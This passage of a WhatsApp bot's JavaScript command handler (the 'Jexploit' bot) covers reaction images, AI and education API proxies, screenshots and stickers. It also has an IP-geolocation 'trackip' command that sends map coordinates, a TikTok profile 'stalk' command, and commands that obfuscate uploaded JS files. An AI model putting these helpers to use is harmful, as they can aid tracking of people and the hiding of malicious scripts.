break;
case "pout":
case "sulking":
await fetchReactionImage({ conn, m, reply, command: 'pout' });
break;
case "handhold":
case "holdinghands":
await fetchReactionImage({ conn, m, reply, command: 'handhold' });
break;
case "spank":
case "spanking":
await fetchReactionImage({ conn, m, reply, command: 'spank' });
break;
case "tickle":
case "tickling":
await fetchReactionImage({ conn, m, reply, command: 'tickle' });
break;
case "cringe":
case "cringing":
await fetchReactionImage({ conn, m, reply, command: 'cringe' });
break;
case "party":
case "partying":
await fetchReactionImage({ conn, m, reply, command: 'party' });
break;
case "celebrate":
case "celebration":
await fetchReactionImage({ conn, m, reply, command: 'celebrate' });
break;
case "generate": {
if (!text) return reply(global.mess.notext);

    const api3Url = `https://api.gurusensei.workers.dev/dream?prompt=${encodeURIComponent(text)}`;
    try {
      await conn.sendMessage(m.chat, { image: { url: api3Url } }, { quoted: m });
    } catch (error) {
      console.error('Error generating image:', error);
      reply(mess.error);
    }
}
break
case 'gemini':
case 'geminai':
case 'gem':
    if (!text) return reply("*Please provide a question. Example: `.gemini Explain quantum physics*`");
    
    try {
        await reply("🤔 Thinking...");
        
        const response = await fetch(`${global.mess.siputzx}/api/ai/gemini?text=${encodeURIComponent(text)}&promptSystem=Act+as+a+helpful+assistant`);
        const data = await response.json();
        
        if (!data.status || !data.data?.response) {
            return reply("❌ Failed to get response from Gemini.");
        }
        
        reply(data.data.response);
        
    } catch (error) {
        console.error('Gemini error:', error);
        reply("❌ Error communicating with Gemini AI.");
    }
    break;
case 'glm':
case 'glm47':
case 'glmflash':
    if (!text) return reply("*Please provide a question. Example: `.glm Introduction to JavaScript*`");
    
    try {
        await reply("🤔 Thinking...");
        
        const response = await fetch(`${global.mess.siputzx}/api/ai/glm47flash?prompt=${encodeURIComponent(text)}&system=You+are+a+helpful+assistant&temperature=0.7`);
        const data = await response.json();
        
        if (!data.status || !data.data?.response) {
            return reply("*Failed to get response from GLM.*");
        }
        
        reply(data.data.response);
        
    } catch (error) {
        console.error('GLM error:', error);
        reply("*Error communicating with GLM AI*.");
    }
    break;
case 'phi2':
case 'phiai':
case 'phi':
    if (!text) return reply("*Please provide a question. Example: `.phi2 How are you*`");
    
    try {
        await reply("🤔 Thinking...");
        
        const response = await fetch(`${global.mess.siputzx}/api/ai/phi2?prompt=${encodeURIComponent(text)}&system=You+are+a+helpful+assistant&temperature=0.7`);
        const data = await response.json();
        
        if (!data.status || !data.data?.response) {
            return reply("*Failed to get response from PHI2*.");
        }
        
        reply(data.data.response);
        
    } catch (error) {
        console.error('PHI2 error:', error);
        reply("*Error communicating with PHI2 AI*.");
    }
 
break
case 'venice':
case 'vai': {
    await veniceAICommand(conn, m.chat, text, m);
    break;
}

case 'mistral': {
    await mistralAICommand(conn, m.chat, text, m);
    break;
}

case 'perplexity': {
    await perplexityAICommand(conn, m.chat, text, m);
    break;
}

case 'bard': {
    await bardAICommand(conn, m.chat, text, m);
    break;
}

case 'gpt4nano':
case 'gpt41nano': {
    await gpt4NanoAICommand(conn, m.chat, text, m);
    break;
}

case 'kelvinai': {
    await kelvinAICommand(conn, m.chat, text, m);
    break;
}

case 'claude': {
    await claudeAICommand(conn, m.chat, text, m);
    break;
}
case "math":
case "simplify": {
    if (!text) return reply(`*Math Helper*\n\nPlease provide a math expression or question to solve.\n\nExample:\n${prefix}math 1 + 1\n${prefix}math 2^8\n${prefix}math integral of x^2`);

    const query = text.trim();
    
    await reply('Solving your math problem... Please wait...');
    await conn.sendMessage(m.chat, { react: { text: '⏳', key: m.key } });

    try {
        // Use the new API from global.api
        const apiUrl = `${global.api}/education/maths?q=${encodeURIComponent(query)}`;
        const response = await axios.get(apiUrl, { timeout: 15000 });

        // Check response status
        if (!response.data?.status) {
            throw new Error('API returned error status');
        }

        const resultText = response.data.result;
        if (!resultText) {
            throw new Error('No result from API');
        }

        // Send the result directly
        await conn.sendMessage(m.chat, {
            text: `*Math Answer*\n\n${resultText}`,
            contextInfo: {
                externalAdReply: {
                    title: `${global.botname} Math`,
                    body: `Powered by Kelvin Tech`,
                    thumbnail: peler, // Use existing thumbnail
                    mediaType: 1,
                    renderLargerThumbnail: false
                }
            }
        }, { quoted: m });

        await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

    } catch (error) {
        console.error('Math API Error:', error.message);
        await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
        reply('❌ Failed to solve your math problem. Please try again later.');
    }
    
}
break
case "physics": {
    if (!text) return reply(`*Physics Helper*\n\nPlease provide a physics question or concept to explain.\n\nExample:\n${prefix}physics What is Newton's first law?\n${prefix}physics F=ma explained`);

    const query = text.trim();
    
    await reply('🔬 Solving your physics question... Please wait...');
    await conn.sendMessage(m.chat, { react: { text: '⚛️', key: m.key } });

    try {
        // Use the new API from global.api
        const apiUrl = `${global.api}/education/physics?q=${encodeURIComponent(query)}`;
        const response = await axios.get(apiUrl, { timeout: 15000 });

        // Check response status
        if (!response.data?.status) {
            throw new Error('API returned error status');
        }

        const resultText = response.data.result;
        if (!resultText) {
            throw new Error('No result from API');
        }

        // Send the result directly
        await conn.sendMessage(m.chat, {
            text: `⚛️ *Physics Answer*\n\n${resultText}`,
            contextInfo: {
                externalAdReply: {
                    title: `${global.botname} Physics`,
                    body: `Powered by ${global.ownername || 'Kelvin Tech'}`,
                    thumbnail: peler, // Use existing thumbnail
                    mediaType: 1,
                    renderLargerThumbnail: false
                }
            }
        }, { quoted: m });

        await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

    } catch (error) {
        console.error('Physics API Error:', error.message);
        await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
        reply('❌ Failed to answer your physics question. Please try again later.');
    }
   
}
break
case "chemistry":
case "chem": {
    if (!text) return reply(`*Chemistry Helper*\n\nPlease provide a chemistry question or concept to explain.\n\nExample:\n${prefix}chemistry What is H2O?\n${prefix}chem Periodic table explained\n${prefix}chemistry acid base reaction`);

    const query = text.trim();
    
    await reply('🧪 Solving your chemistry question... Please wait...');
    await conn.sendMessage(m.chat, { react: { text: '🧪', key: m.key } });

    try {
        // Use the new API from global.api
        const apiUrl = `${global.api}/education/chemistry?q=${encodeURIComponent(query)}`;
        const response = await axios.get(apiUrl, { timeout: 15000 });

        // Check response status
        if (!response.data?.status) {
            throw new Error('API returned error status');
        }

        const resultText = response.data.result;
        if (!resultText) {
            throw new Error('No result from API');
        }

        // Send the result directly
        await conn.sendMessage(m.chat, {
            text: `*Chemistry Answer*\n\n${resultText}`,
            contextInfo: {
                externalAdReply: {
                    title: `${global.botname} Chemistry`,
                    body: `Powered by Kelvin Tech`,
                    thumbnail: peler, // Use existing thumbnail
                    mediaType: 1,
                    renderLargerThumbnail: false
                }
            }
        }, { quoted: m });

        await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

    } catch (error) {
        console.error('Chemistry API Error:', error.message);
        await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
        reply('❌ Failed to answer your chemistry question. Please try again later.');
    }
   
}
break
case 'dictionary': {
    if (!text) return reply(`*Dictionary*\n\nPlease provide a word to define.\n\nExample:\n${prefix}dictionary cat\n${prefix}define hello\n${prefix}dict computer`);

    const word = text.trim().toLowerCase();
    
    // Send processing message
    await reply(`🔍 Searching definition for: *${word}*...`);
    await conn.sendMessage(m.chat, { react: { text: '📖', key: m.key } });

    try {
        // Call the dictionary API
        const apiUrl = `${global.api}/education/dictionary?q=${encodeURIComponent(word)}`;
        const response = await axios.get(apiUrl, { timeout: 15000 });
        
        // Check response
        if (!response.data?.status || !response.data?.result) {
            throw new Error('Invalid API response');
        }

        const data = response.data.result;
        
        // Format the dictionary entry
        let definitionText = `📖 *Dictionary: ${data.word}*\n\n`;
        
        // Add phonetics if available
        if (data.phonetics && data.phonetics.length > 0) {
            const pronunciation = data.phonetics.find(p => p.text) || data.phonetics[0];
            if (pronunciation.text) {
                definitionText += `🔊 *Pronunciation:* ${pronunciation.text}\n`;
            }
        }
        
        definitionText += `\n`;
        
        // Add meanings
        if (data.meanings && data.meanings.length > 0) {
            data.meanings.forEach((meaning, index) => {
                definitionText += `*${meaning.partOfSpeech.toUpperCase()}*\n`;
                
                if (meaning.definitions && meaning.definitions.length > 0) {
                    // Show first 3 definitions to avoid long messages
                    meaning.definitions.slice(0, 3).forEach((def, i) => {
                        definitionText += `${i+1}. ${def.definition}\n`;
                        
                        // Add example if available
                        if (def.example) {
                            definitionText += `   _\"${def.example}\"_\n`;
                        }
                    });
                    
                    if (meaning.definitions.length > 3) {
                        definitionText += `   *+${meaning.definitions.length - 3} more definitions*\n`;
                    }
                }
                
                // Add synonyms if available
                if (meaning.synonyms && meaning.synonyms.length > 0) {
                    definitionText += `   *Synonyms:* ${meaning.synonyms.slice(0, 5).join(', ')}`;
                    if (meaning.synonyms.length > 5) {
                        definitionText += ` +${meaning.synonyms.length - 5} more`;
                    }
                    definitionText += `\n`;
                }
                
                definitionText += `\n`;
            });
        }
        
        // Add source
        if (data.sourceUrls && data.sourceUrls.length > 0) {
            definitionText += `📚 *Source:* ${data.sourceUrls[0]}\n`;
        }
        
        // Check if message is too long and truncate if needed
        if (definitionText.length > 4000) {
            definitionText = definitionText.substring(0, 4000) + '\n\n_...definition truncated (too long)_';
        }

        await conn.sendMessage(m.chat, { text: definitionText }, { quoted: m });
        await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

    } catch (error) {
        console.error('Dictionary API Error:', error.message);
        await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
        
        let errorMsg = `❌ Could not find definition for "*${word}*". `;
        if (error.message.includes('timeout')) {
            errorMsg += 'Request timed out.';
        } else if (error.response?.status === 404) {
            errorMsg = `❌ No definition found for "*${word}*". Please check the spelling.`;
        } else {
            errorMsg += 'Please try again later.';
        }
        reply(errorMsg);
    }
    break;
}
case 'poem':
case 'randompoem': {
    // Send processing message
    await reply('Finding a random poem for you... Please wait...');
    await conn.sendMessage(m.chat, { react: { text: '📖', key: m.key } });

    try {
        // the random poem API
        const apiUrl = `${global.api}/education/randompoem`;
        const response = await axios.get(apiUrl, { timeout: 15000 });
        
        // Check response
        if (!response.data?.status || !response.data?.result) {
            throw new Error('Invalid API response');
        }

        const poem = response.data.result;
        
        // Format the poem beautifully
        let poemText = `📜 *${poem.title}*\n`;
        poemText += `✍️ *by ${poem.author}*\n\n`;
        
        // Add the poem lines
        if (poem.lines && poem.lines.length > 0) {
            poemText += poem.lines.join('\n');
        } else if (poem.fullText) {
            poemText += poem.fullText;
        }
        
        // Add line count at the bottom
        if (poem.lineCount) {
            poemText += `\n\n_━━━━━━━━━━━━━━_\n📊 *${poem.lineCount} lines*`;
        }

        await conn.sendMessage(m.chat, { text: poemText }, { quoted: m });
        await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

    } catch (error) {
        console.error('Random Poem API Error:', error.message);
        await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
        
        let errorMsg = '❌ Failed to fetch a random poem. ';
        if (error.message.includes('timeout')) {
            errorMsg += 'Request timed out.';
        } else {
            errorMsg += 'Please try again later.';
        }
        reply(errorMsg);
    }
    break;
}
case 'fruit':
case 'fruitinfo': {
    if (!text) return reply(`🍎 *Fruit Information*\n\nPlease provide a fruit name.\n\nExample:\n${prefix}fruit apple\n${prefix}fruitinfo banana\n${prefix}fruit orange`);

    const fruitName = text.trim().toLowerCase();
    
    // Send processing message
    await reply(`🔍 Searching for information about: *${fruitName}*...`);
    await conn.sendMessage(m.chat, { react: { text: '🍊', key: m.key } });

    try {
        // Call the fruit API
        const apiUrl = `${global.api}/education/fruit?q=${encodeURIComponent(fruitName)}`;
        const response = await axios.get(apiUrl, { timeout: 10000 });
        
        // Check response
        if (!response.data?.status || !response.data?.result) {
            throw new Error('Invalid API response');
        }

        const fruit = response.data.result;
        
        // Format the fruit information
        let fruitText = `🍎 *Fruit: ${fruit.name}*\n\n`;
        fruitText += `📚 *Scientific Classification*\n`;
        fruitText += `• Family: ${fruit.family || 'N/A'}\n`;
        fruitText += `• Genus: ${fruit.genus || 'N/A'}\n`;
        fruitText += `• Order: ${fruit.order || 'N/A'}\n\n`;
        
        // Add nutrition information if available
        if (fruit.nutritions) {
            fruitText += `*Nutrition Facts (per 100g)*\n`;
            fruitText += `• Calories: ${fruit.nutritions.calories || 0} kcal\n`;
            fruitText += `• Fat: ${fruit.nutritions.fat || 0}g\n`;
            fruitText += `• Sugar: ${fruit.nutritions.sugar || 0}g\n`;
            fruitText += `• Carbohydrates: ${fruit.nutritions.carbohydrates || 0}g\n`;
            fruitText += `• Protein: ${fruit.nutritions.protein || 0}g\n`;
        }

        await conn.sendMessage(m.chat, { text: fruitText }, { quoted: m });
        await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

    } catch (error) {
        console.error('Fruit API Error:', error.message);
        await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
        
        let errorMsg = `❌ Could not find information for "${fruitName}". `;
        if (error.message.includes('timeout')) {
            errorMsg += 'Request timed out.';
        } else if (error.response?.status === 404) {
            errorMsg = `❌ No information found for "${fruitName}". Please check the spelling.`;
        } else {
            errorMsg += 'Please try again later.';
        }
        reply(errorMsg);
    }
    break;
}
case 'book':
case 'booksearch': {
    if (!text) return reply(`📚 *Book Search*\n\nPlease provide a book title to search.\n\nExample:\n${prefix}book a doll's house\n${prefix}booksearch harry potter\n${prefix}book moby dick`);

    const query = text.trim();
    
    // Send processing message
    await reply(`🔍 Searching for books: *${query}*...`);
    await conn.sendMessage(m.chat, { react: { text: '📚', key: m.key } });

    try {
        // Call the book search API
        const apiUrl = `${global.api}/education/booksearch?q=${encodeURIComponent(query)}`;
        const response = await axios.get(apiUrl, { timeout: 15000 });
        
        // Check response
        if (!response.data?.status || !response.data?.result || response.data.result.length === 0) {
            throw new Error('No books found');
        }

        const books = response.data.result;
        
        // Format the results
        let bookText = `📚 *Book Search Results for "${query}"*\n\n`;
        bookText += `━━━━━━━━━━━━━━━━━━\n\n`;
        
        // Show first 3 books to avoid long messages
        const maxBooks = Math.min(books.length, 3);
        
        for (let i = 0; i < maxBooks; i++) {
            const book = books[i];
            
            bookText += `📖 *${i+1}. ${book.title}*\n`;
            
            // Add authors
            if (book.authors && book.authors.length > 0) {
                const authorNames = book.authors.map(a => a.name).join(', ');
                bookText += `✍️ *Author:* ${authorNames}\n`;
            }
            
            // Add brief summary (truncated)
            if (book.summary) {
                const shortSummary = book.summary.length > 200 
                    ? book.summary.substring(0, 200) + '...' 
                    : book.summary;
                bookText += `📝 *Summary:* ${shortSummary}\n`;
            }
            
            // key metadata
            bookText += `📊 *Downloads:* ${book.downloadCount?.toLocaleString() || 0}\n`;
            bookText += `🔤 *Language:* ${book.languages?.join(', ') || 'en'}\n`;
            
            if (book.subjects && book.subjects.length > 0) {
                const subjects = book.subjects.slice(0, 2).join(' • ');
                bookText += `🏷️ *Topics:* ${subjects}`;
                if (book.subjects.length > 2) bookText += ` +${book.subjects.length - 2} more`;
                bookText += `\n`;
            }
            
            bookText += `\n━━━━━━━━━━━━━━━━━━\n\n`;
        }
        
        if (books.length > 3) {
            bookText += `_...and ${books.length - 3} more results. Search more specifically for detailed results._`;
        }

        await conn.sendMessage(m.chat, { text: bookText }, { quoted: m });
        await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

    } catch (error) {
        console.error('Book Search API Error:', error.message);
        await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
        
        let errorMsg = `❌ No books found for "${query}". `;
        if (error.message.includes('timeout')) {
            errorMsg = '❌ Request timed out. Please try again.';
        } else if (error.message.includes('No books found')) {
            errorMsg = `❌ No books found matching "${query}". Try a different title.`;
        } else {
            errorMsg += 'Please try again later.';
        }
        reply(errorMsg);
    }
    break;
}
case "helpers": {
    const search = (args && args.length) ? args.join(" ").toLowerCase() : "";

// Check if global.helpersList exists and is an array
const helpersList = Array.isArray(global.mess.helpersList) ? global.mess.helpersList : [];

const filtered = helpersList.filter(helper =>
    helper && helper.country && (helper.country.toLowerCase().includes(search))
);

if (!filtered.length) {
    return reply(`x No helper found for "${search}".\nTry using: *.helpers* to see all.`);
}
    filtered.sort((a, b) => (a.country || "").localeCompare(b.country || ""));

    let text = `*🌍 Jexploit Verified Helpers*\n\n`;
    filtered.forEach((helper, index) => {
      text += `${index + 1}. ${helper.flag || ""} *${helper.country || "N/A"}*\n   • ${helper.name || "N/A"}: ${helper.number || "N/A"}\n\n`;
    });

    text += `✅ Jexploit Team\n`;
    text += `📢 For more information and updates? Join our support group:\n👉 https://chat.whatsapp.com/LSbOiemulBC5eyiCrLcYub?mode=gi_t\n`;
    text += `⚠️ Charges may apply depending on the service provided.`;

    reply(text);
}
break
case "flux": {
   try {
if (!text) return reply(`*Usage:* ${command} <prompt>\n\n*Example:* ${command} cat`);
    

    await reply('> *Jexploit ᴘʀᴏᴄᴇssɪɴɢ ɪᴍᴀɢᴇ...*');

    const apiUrl = `https://apis.davidcyril.name.ng/flux?prompt=${encodeURIComponent(text)}`;

    await conn.sendMessage(m.chat, { image: { url: apiUrl }, caption: `🎨 *FLUX IMAGE GENERATOR*\n\n📄 *PROMPT:* ${text}\n\n> ᴘᴏᴡᴇʀᴇᴅ ʙʏ Jexploit` }, { quoted: m });
  } catch (error) {
    console.error('Error in Flux command:', error);
    reply(`*AN ERROR OCCURRED!! MESSAGE :*\n\n> ${error.message}`);
      }
}
break
case "toaudio": {
const quoted = m.quoted ? m.quoted : null;
  const mime = quoted?.mimetype || "";
    if (!quoted) return reply('*Reply to a video to convert it to audio!*');
    if (!/video/.test(mime)) return reply('*Only videos can be converted to audio!*');

    try {
      let buffer = await quoted.download();
      let converted = await toAudio(buffer, 'mp4');

      await conn.sendMessage(m.chat, { audio: converted.data, mimetype: 'audio/mpeg' }, { quoted: m });
      await converted.delete();
    } catch (e) {
      console.error(e);
      reply('*Failed to convert video to audio!*');
    }
}
break
case 'trackip': {
if (!text) return m.reply(`*Example:* ${prefix + command} 112.90.150.204`);
try {
let res = await fetch(`https://ipwho.is/${text}`).then(result => result.json());

const formatIPInfo = (info) => {
 return `
*IP Information*
• IP: ${info.ip || 'N/A'}
• Success: ${info.success || 'N/A'}
• Type: ${info.type || 'N/A'}
• Continent: ${info.continent || 'N/A'}
• Continent Code: ${info.continent_code || 'N/A'}
• Country: ${info.country || 'N/A'}
• Country Code: ${info.country_code || 'N/A'}
• Region: ${info.region || 'N/A'}
• Region Code: ${info.region_code || 'N/A'}
• City: ${info.city || 'N/A'}
• Latitude: ${info.latitude || 'N/A'}
• Longitude: ${info.longitude || 'N/A'}
• Is EU: ${info.is_eu ? 'Yes' : 'No'}
• Postal: ${info.postal || 'N/A'}
• Calling Code: ${info.calling_code || 'N/A'}
• Capital: ${info.capital || 'N/A'}
• Borders: ${info.borders || 'N/A'}
• Flag:
 - Image: ${info.flag?.img || 'N/A'}
 - Emoji: ${info.flag?.emoji || 'N/A'}
 - Emoji Unicode: ${info.flag?.emoji_unicode || 'N/A'}
• Connection:
 - ASN: ${info.connection?.asn || 'N/A'}
 - Organization: ${info.connection?.org || 'N/A'}
 - ISP: ${info.connection?.isp || 'N/A'}
 - Domain: ${info.connection?.domain || 'N/A'}
• Timezone:
 - ID: ${info.timezone?.id || 'N/A'}
 - Abbreviation: ${info.timezone?.abbr || 'N/A'}
 - Is DST: ${info.timezone?.is_dst ? 'Yes' : 'No'}
 - Offset: ${info.timezone?.offset || 'N/A'}
 - UTC: ${info.timezone?.utc || 'N/A'}
 - Current Time: ${info.timezone?.current_time || 'N/A'}
`;
};

if (!res.success) throw new Error(`IP ${text} not found!`);
await dave.sendMessage(m.chat, { location: { degreesLatitude: res.latitude, degreesLongitude: res.longitude } }, { ephemeralExpiration: 604800 });
const delay = (ms) => new Promise(resolve => setTimeout(resolve, ms));
await delay(2000);
m.reply(formatIPInfo(res)); 
} catch (e) { 
m.reply(`Error: Unable to retrieve data for IP ${text}`);
}
}
break    
case "tts2": {
  if(!text) return reply("`provide a query`");
 reply(`processing your query`);
  try {
    let anu = `https://api.siputzx.my.id/api/tools/tts?text=${encodeURIComponent(text)}&voice=jv-ID-DimasNeural&rate=0%&pitch=0Hz&volume=0%`;
    const response = await axios.get(anu, {
      responseType: 'arraybuffer'
    });
    let buffer = response.data;

    conn.sendMessage(m.chat, {
      audio: buffer,
      mimetype: "audio/mpeg",
      mp3: true
    })
  } catch (err) {
    console.log(err);
    return err;
  }
}
break
case 'ttp':
case 'texttosticker':
case 'textsticker': {
    if (!text) return reply(`Example: ${prefix}ttp Kevin`);

    try {
        const apiUrl = `https://api.princetechn.com/api/tools/ttp?apikey=prince&query=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (!response.data?.success || !response.data?.image_url) {
            return reply(`Failed to generate image.`);
        }

        // Download the image
        const imageBuffer = await axios({
            method: 'GET',
            url: response.data.image_url,
            responseType: 'arraybuffer'
        });

        await conn.sendImageAsSticker(m.chat, Buffer.from(imageBuffer.data), m, {
            packname: global.packname || 'JEXPLOIT-BOT',
            author: global.author || 'Kelvin Tech'
        });

    } catch (error) {
        console.error('TTP error:', error.message);
        reply(`Error: ${error.message}`);
    }
    
}
break
case "texttovideo":
case "text2video":
case "aivideo": {
if (!args.length) {
            return reply(`🎬 *AI Video Generator*\n\nUsage: *${prefix + command} <prompt>*\n\nExample:\n${prefix + command} A cat surfing on a rainbow`);
        }

        // Get the full prompt from args
        const prompt = args.join(' ');
        
        // Optional: Check for aspect ratio in args (e.g., --16:9)
        let aspect = '9:16'; // default
        let cleanPrompt = prompt;
        
        if (prompt.includes('--')) {
            const parts = prompt.split('--');
            cleanPrompt = parts[0].trim();
            const aspectArg = parts[1]?.trim();
            if (['16:9', '9:16', '1:1'].includes(aspectArg)) {
                aspect = aspectArg;
            }
        }

        // Send initial processing message
        await conn.sendMessage(m.chat, { 
            text: `🎥 *Generating AI Video...*\n\n📝 *Prompt:* ${cleanPrompt}\n📐 *Aspect:* ${aspect}\n⏳ *Please wait (5-30 seconds)...*`,
            react: { text: '🎬', key: m.key }
        });

        try {
            // Call the API
            const apiUrl = `https://text2video.officialhectormanuel.workers.dev/generate?prompt=${encodeURIComponent(cleanPrompt)}&aspect=${aspect}`;
            
            const response = await fetch(apiUrl);
            const data = await response.json();

            if (!data.status || !data.download_url) {
                throw new Error('API returned error');
            }

            // Download the generated video
            const videoBuffer = await getBuffer(data.download_url);
            
            // Send the video
            await conn.sendMessage(m.chat, {
                video: videoBuffer,
                caption: `🎬 *Ai video generated successfully*`,
                mimetype: 'video/mp4'
            }, { quoted: m });

            // React with success
            await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

        } catch (error) {
            console.error('AI Video Error:', error);
            reply(`❌ *Failed to generate video*\n\nPlease try again later or use a different prompt.\n\n*Tip:* Keep prompts short and descriptive.`);
        }
} 
break; 
//======[OTHER MENU CMDS]===
case "sswebtab": {
const q = args.join(" ");
    if (!q) return reply(`Please provide a URL to screenshot!`);
    
    const apiURL = `https://api.tioo.eu.org/sstab?url=${q}`;
    
    try {
      await conn.sendMessage(m.chat, { image: { url: apiURL } }, { quoted: m });
    } catch (error) {
      console.error('Error generating screenshot:', error);
      reply("An error occurred.");
    }
}
break 
case "ss2": {
 const q = args.join(" ");
    if (!q) return reply(`Please provide a URL to screenshot!`);
    
    const apiURL = `${global.mess.siputzx}/api/tools/ssweb?url=${q}&theme=light&device=mobile`;
    
    try {
      await conn.sendMessage(m.chat, { image: { url: apiURL } }, { quoted: m });
    } catch (error) {
      console.error('Error generating screenshot:', error);
      reply("An error occurred while generating the image.");
    }
}
break
case "ss": {
try {
    const url = args[0];
    if (!url) return reply("❌ Please provide a URL\nExample: .screenshot https://google.com");
    if (!url.startsWith("http")) return reply("❌ URL must start with http:// or https://");

    // ASCII loading bars with percentage
    const loadingBars = [
        { percent: 10, bar: "[▓░░░░░░░░░]", text: "✦ Initializing capture..." },
        { percent: 20, bar: "[▓▓░░░░░░░░]", text: "✦ Connecting to website..." },
        { percent: 30, bar: "[▓▓▓░░░░░░░]", text: "✦ Loading page content..." },
        { percent: 40, bar: "[▓▓▓▓░░░░░░]", text: "✦ Rendering elements..." },
        { percent: 50, bar: "[▓▓▓▓▓░░░░░]", text: "✦ Processing JavaScript..." },
        { percent: 60, bar: "[▓▓▓▓▓▓░░░░]", text: "✦ Capturing viewport..." },
        { percent: 70, bar: "[▓▓▓▓▓▓▓░░░]", text: "✦ Scrolling page..." },
        { percent: 80, bar: "[▓▓▓▓▓▓▓▓░░]", text: "✦ Finalizing screenshot..." },
        { percent: 90, bar: "[▓▓▓▓▓▓▓▓▓░]", text: "✦ Optimizing image..." },
        { percent: 100, bar: "[▓▓▓▓▓▓▓▓▓▓]", text: "✓ Capture complete!" }
    ];

    // Send initial message
    const loadingMsg = await conn.sendMessage(from, {
        text: "🔄 Starting screenshot capture...\n✦ Please wait..."
    }, { quoted: mek });

    // Animate loading progress
    for (const frame of loadingBars) {
        await sleep(800);
        await conn.relayMessage(from, {
            protocolMessage: {
                key: loadingMsg.key,
                type: 14,
                editedMessage: {
                    conversation: `📸 ${frame.bar} ${frame.percent}%\n${frame.text}`
                }
            }
        }, {});
    }

    // Final update before sending
    await sleep(800);
    await conn.relayMessage(from, {
        protocolMessage: {
            key: loadingMsg.key,
            type: 14,
            editedMessage: {
                conversation: "✅ Screenshot Captured!\n✦ Sending now..."
            }
        }
    }, {});

    await sleep(1000);

    // Send the actual screenshot
    await conn.sendMessage(from, {
        image: { url: `https://image.thum.io/get/fullpage/${url}` },
        caption: "- 🖼️ *Screenshot Generated*\n\n" +
                `> ᴘᴏᴡᴇʀᴇᴅ ʙʏ ${global.botname}💪 💜`
    }, { quoted: mek });

  } catch (error) {
    console.error("Error:", error);
    reply("❌ Failed to capture screenshot\n✦ Please try again later");
  }
}
break
case "sswebpc": {
const q = args.join(" ");
    if (!q) return reply(`Please provide a URL to screenshot!`);
    
    const apiURL = `${global.mess.siputzx}/api/tools/ssweb?url=${q}&theme=light&device=tablet`;
    
    try {
      await conn.sendMessage(m.chat, { image: { url: apiURL } }, { quoted: m });
    } catch (error) {
      console.error('Error generating screenshot:', error);
      reply("An error occurred.");
    }
}
break
case "obfuscate2": {
    const tmpDir = './tmp';
    if (!fs.existsSync(tmpDir)) {
        fs.mkdirSync(tmpDir, { recursive: true });
    }
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || mime !== "application/javascript") {
        return conn.sendMessage(m.chat, { text: "❌ *Error:* Reply to a `.js` file with `.obfuscate`!" }, { quoted: m });
    }
    try {
        const media = await quoted.download();
        const tempFile = `./tmp/original-${Date.now()}.js`;
        await fs.promises.writeFile(tempFile, media);

        conn.sendMessage(m.chat, { text: "🔒 Obfuscation started..." }, { quoted: m });

        const obfuscatedFile = await obfuscateJS(tempFile);

        await conn.sendMessage(m.chat, { text: "✅ Obfuscation complete! Sending file..." }, { quoted: m }); 
 
        await conn.sendMessage(m.chat, { document: fs.readFileSync(obfuscatedFile), mimetype: "text/javascript", fileName: "obfuscated.js" });

        await fs.promises.unlink(tempFile);
        await fs.promises.unlink(obfuscatedFile);
    } catch (error) {
        conn.sendMessage(from, { text: `❌ *Error:* ${error.message}` }, { quoted: m });
    }
    
}
break
case "enc":
case "encrypt":
case "obfuscate": {
    const tmpDir = './tmp';
    if (!fs.existsSync(tmpDir)) {
        fs.mkdirSync(tmpDir, { recursive: true });
    }
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || mime !== "application/javascript") {
        return conn.sendMessage(m.chat, { text: "❌ *Error:* Reply to a `.js` file with `.encrypt`!" }, { quoted: m });
    }
    try {
        const media = await quoted.download();
        const tempFile = `./tmp/original-${Date.now()}.js`;
        await fs.promises.writeFile(tempFile, media);

        conn.sendMessage(m.chat, { text: "🔒 Obfuscation started..." }, { quoted: m });

        const obfuscatedFile = await encryptCommand(tempFile);

        await conn.sendMessage(m.chat, { text: "✅ Obfuscation complete! Sending file..." }, { quoted: m }); 
 
        await conn.sendMessage(m.chat, { document: fs.readFileSync(obfuscatedFile), mimetype: "text/javascript", fileName: "obfuscated.js" });

        await fs.promises.unlink(tempFile);
        await fs.promises.unlink(obfuscatedFile);
    } catch (error) {
        conn.sendMessage(from, { text: `❌ *Error:* ${error.message}` }, { quoted: m });
    }
    
}
break
case 'tiktokstalk':
case 'ttstalk': {
  if (!text) return reply(`Username? `)
let res = await fg.ttStalk(args[0])
let txt = `
┌──「 *TIKTOK STALK* 
──「 *TIKTOK STALK* 
▢ *🔖Number:* ${res.name}
▢ *🔖Username:* ${res.username}
▢ *👥followers:* ${res.followers}
▢ *🫂following:* ${res.following}
▢ *📌Desc:* ${res.desc}

▢ *🔗 Link* : https://tiktok.com/${res.username}
└────────────`
await conn.sendMessage(m.chat, {image: { url: res.profile}, caption: txt}, {quoted: m })
}
break 
case 's':
case "sticker": {
const quoted = m.quoted || m.msg?.quoted;
    if (!quoted) {
      return reply(`Send or reply to images, videos, or gifs with captions ${prefix + command}`);
    }

    const mime = quoted.mimetype || quoted.msg?.mimetype;
    if (!mime) {
      return reply(`The quoted message does not contain media. Please send or reply to an image, video, or gif.`);
    }

    const swns = args.join(" ");
    const pcknms = swns.split("|")[0];
    const atnms = swns.split("|")[1];

    try {
      if (/image/.test(mime)) {
        const media = await quoted.download();
        await conn.sendImageAsSticker(m.chat, media, m, {
          packname: pcknms ? pcknms : global.packname,
          author: atnms ? atnms : global.author,
        });
      }
      else if (/video/.test(mime)) {
        if ((quoted.msg || quoted).seconds > 10) {
          return reply("The video length must be 10 seconds or less. Please try again.");
        }
        const media = await quoted.download();
